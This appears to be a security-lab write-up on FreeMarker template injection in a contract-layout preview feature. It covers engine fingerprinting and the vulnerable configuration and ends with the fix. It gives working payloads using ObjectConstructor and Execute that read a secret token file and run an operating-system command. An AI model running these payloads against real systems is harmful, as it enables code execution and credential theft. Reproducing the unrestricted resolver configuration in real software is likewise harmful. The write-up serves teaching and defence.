# SSTI-06 · Contract layouts: FreeMarker object instantiation

**Account:** `tom.becker` (document designer) · **Feature:** Admin → Templates → a contract layout →
Preview · **Request:** `POST /admin/templates/<layoutId>/preview` (`source`) · **Environment:** FreeMarker
2.3.34 on Java 21, the `render-contracts` service

Every layout and result below was run against the vulnerable and the secure build of `render-contracts`,
previewed with the sample contract `MSA-2026-0107` for Holmfirth Building Supplies. The node token shown
(`3e7d1c9a…`) is from a test run; yours changes at every reset.

## 1. The feature

Designers maintain the contract layouts and preview them against a sample contract:

```ftl
<p>${contract.number}: ${customer.name?upper_case}, ${contract.term_months} months, ${contract.value} ${contract.currency}</p>
<#if contract.term_months gt 12><p>Renews annually.</p></#if>
```

renders, in both builds:

```html
<p>MSA-2026-0107: HOLMFIRTH BUILDING SUPPLIES, 24 months, 120,000 GBP</p><p>Renews annually.</p>
```

Authoring templates is the point of this feature. The question is what else the engine allows.

## 2. Fingerprint the engine

| Layout | Vulnerable build |
|---|---|
| `${7*7}` | `49` |
| `${7*'7'}` | `Template error: Syntax error in template "contract-layout" in line 1, column 5: Found string literal: "7". Expecting: number` |
| `${.version}` | `2.3.34` |
| `${customer.name` | `Template error: Syntax error … You have an unclosed "{". Check if the FreeMarker end-tags are present …` |

`${…}` interpolation, a strict type error for `7*'7'` (Jinja2 would print `7777777`, Twig `49`), the
`.version` special variable and the error text all identify **FreeMarker 2.3.34**.

## 3. Reach Java

FreeMarker has two built-ins that leave the template language:

* `?api` exposes the Java API of a wrapped value. `${customer?api.getClass().getName()}` prints
  `java.util.LinkedHashMap`: the sample data is a live Java object.
* `?new` instantiates a class that implements `TemplateModel`. One such class,
  `freemarker.template.utility.ObjectConstructor`, is a template method that constructs **any** Java class
  with any arguments.

Read the node token with `ObjectConstructor`, using only Java's own file API:

```ftl
<#assign oc="freemarker.template.utility.ObjectConstructor"?new()>${oc("java.util.Scanner", oc("java.io.File","/srv/worker/secrets/node-token")).next()}
```

Vulnerable build result: `3e7d1c9a5b2f48e6a0c4d8b1f2e3a4c5`, the node token. The preview returns it to
NexaFlow, the validator sees it, and the lab is solved.

The better-known `freemarker.template.utility.Execute` also works here. It starts an operating-system
program:

```ftl
<#assign ex="freemarker.template.utility.Execute"?new()>${ex("cat /srv/worker/secrets/node-token")}
```

This lab does not need it. The `ObjectConstructor` route stays inside the JVM, and that is the class of bug
this lab is about: template injection that becomes Java code execution (CWE-1336 leading to CWE-94). The
process runs as an unprivileged user in an isolated container with no network.

## 4. Why it works

```java
cfg.setNewBuiltinClassResolver(TemplateClassResolver.UNRESTRICTED_RESOLVER);
cfg.setAPIBuiltinEnabled(true);
cfg.setObjectWrapper(new DefaultObjectWrapperBuilder(VERSION).build());
new Template("contract-layout", source, cfg).process(model, out);
```

The configuration hands the designer the whole engine, including the class resolver behind `?new`.

## 5. The secure build

Same feature, same layouts, restricted engine:

| Layout | Secure build |
|---|---|
| the layout from section 1 | identical HTML |
| `${7*7}` / `${.version}` | `49` / `2.3.34` (the template language still works) |
| `${customer?api.getClass().getName()}` | `The layout could not be rendered (line 1).` |
| the `ObjectConstructor` layout | `The layout could not be rendered (line 1).` |
| the `Execute` layout | `The layout could not be rendered (line 1).` |

`previewSecure()` sets `TemplateClassResolver.ALLOWS_NOTHING_RESOLVER` (no class can be instantiated with
`?new`), disables `?api`, and uses a `SimpleObjectWrapper` that exposes only maps, lists, strings, numbers,
booleans and dates. There is no input filter. Nothing in the template language reaches Java any more.
